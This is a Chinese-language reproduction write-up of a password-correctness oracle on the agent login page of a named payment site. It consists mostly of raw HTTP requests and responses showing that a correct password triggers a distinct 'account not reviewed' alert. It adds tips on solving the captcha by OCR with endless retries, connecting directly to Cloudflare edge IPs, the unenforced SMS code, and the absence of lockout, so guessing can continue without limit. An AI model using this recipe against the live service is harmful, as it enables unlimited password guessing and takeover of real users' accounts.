# KoiPayment 代理商后台 /agent/login.aspx 口令正确性 oracle（CWE-204）

## 前置条件
1. 已知一个真实用户名（目标账号库与主站 /register、/login 共享；可用同库自建注册号作阳性对照）。
2. 该用户名对应的正确口令（实测用我方自行注册、仍待审核的 `koitest2231a` / `Test@12345` 作阳性对照；自建号即可，无需真实账号）。
3. 能 OCR 图形验证码：`/codeimage.aspx?code=<随机数>` 返回 70x22 PNG，ddddocr 单次命中约 20-30%，失败可无限重取。
4. 网络姿势：本机代理（mitm）可能 502，用原生 TLS 直连 Cloudflare 边缘（如 104.21.15.35:2096 / 172.67.161.76:2096，SNI+Host=admin.koipayment.net）最稳。

## 复现步骤（三步差分）
### 步骤 0：取登录页与验证码
```
GET /agent/login.aspx HTTP/1.1
Host: admin.koipayment.net
User-Agent: Mozilla/5.0 ... Chrome/130
```
→ HTTP/1.1 200 OK, Set-Cookie: ASP.NET_SessionId=...，6843B。
页面含 `__VIEWSTATE` / `__VIEWSTATEGENERATOR` / `__EVENTVALIDATION` 及表单字段
`username / password / CCode / messageVerifyCode`（另有 verifyCodeError / messageCodeError / passwordError / closeBrowserError / noRoleError 回填位）。

```
GET /codeimage.aspx?code=<随机数> HTTP/1.1
Host: admin.koipayment.net
Cookie: ASP.NET_SessionId=...
```
→ HTTP/1.1 200 OK, Content-Type: image/png，70x22 PNG（验证码与会话绑定）。

### 步骤 1：阳性对照（口令正确 → 独立「未审核」分支；短信码未强制）
```
POST /agent/login.aspx HTTP/1.1
Host: admin.koipayment.net
Content-Type: application/x-www-form-urlencoded
Cookie: ASP.NET_SessionId=...

__VIEWSTATE=...&__VIEWSTATEGENERATOR=...&__EVENTVALIDATION=...&returnUrl=
&username=koitest2231a&password=Test@12345&CCode=<ocr>&messageVerifyCode=
&verifyCodeError=&messageCodeError=&passwordError=&closeBrowserError=&noRoleError=
```
→ HTTP/1.1 200 OK len=7041，页面脚本：
`alert('账户未审核,详情: https://t.me/KoiPay')`
判读：能走到「账户未审核」分支 = 口令正确；同时 messageVerifyCode 留空不影响 ⇒ 短信二次码在口令校验阶段未强制。

### 步骤 2：阴性对照（口令错误 → 统一文案）
同步骤 1 表单，`password=Zz-WrongPw-991`：
→ HTTP/1.1 200 OK len=7051，`alert('用户名或者密码错误,请重新输入!')`
两步差分证明「账户未审核」确由口令正确触发 ⇒ 口令正确性 oracle 成立。

### 步骤 3：负控（不存在用户，排除账号状态泄露混淆）
同表单，`username=qzv7x2k&password=probe-Xq9`（不存在用户）：
→ 与步骤 2 完全相同文案。
⇒ 不存在用户名枚举 oracle，反证上述差分是口令正确性而非账号状态泄露。

## 判据速查
| 分支 | body 特征 | 含义 |
|---|---|---|
| `alert('账户未审核,详情: https://t.me/KoiPay')` | len≈7041 | **口令正确**（账户待审核） |
| `alert('用户名或者密码错误,请重新输入!')` | len≈7051 | 口令错误 或 用户不存在 |
| 验证码错 | CCode 相关错误分支 | 换随机数重取验证码即可 |

## 实测观察
- 60+ 次请求连发无锁定、无限速、无验证码升级 ⇒ 可无限次在线口令验证（控制噪声即可）。
- 登录面与主站 /register、/login 共享账号库（自建 koitest2231a 在该面同状态可见）。
- 残留证据：control2_post.html / control3_result.json / attempts_admin_agent.json / uapi_attempts.json。

## 失败时的常见原因
1. 本地代理 502：改原生 TLS 直连 CF 边缘（ssl socket + SNI/Host 对齐），或 --noproxy '*'。
2. 一直返回验证码错误：验证码与会话绑定——每次尝试必须用同一会话取码+提交；OCR 失败就重取（命中率低属正常）。
3. `__VIEWSTATE/__EVENTVALIDATION` 过期或不匹配：每次会话先 GET 登录页刷新三个隐藏字段。
4. 文案两种都不出现（如出现短信码相关分支）：目标可能已改版强制 messageVerifyCode，此 oracle 失效，勿硬猜。
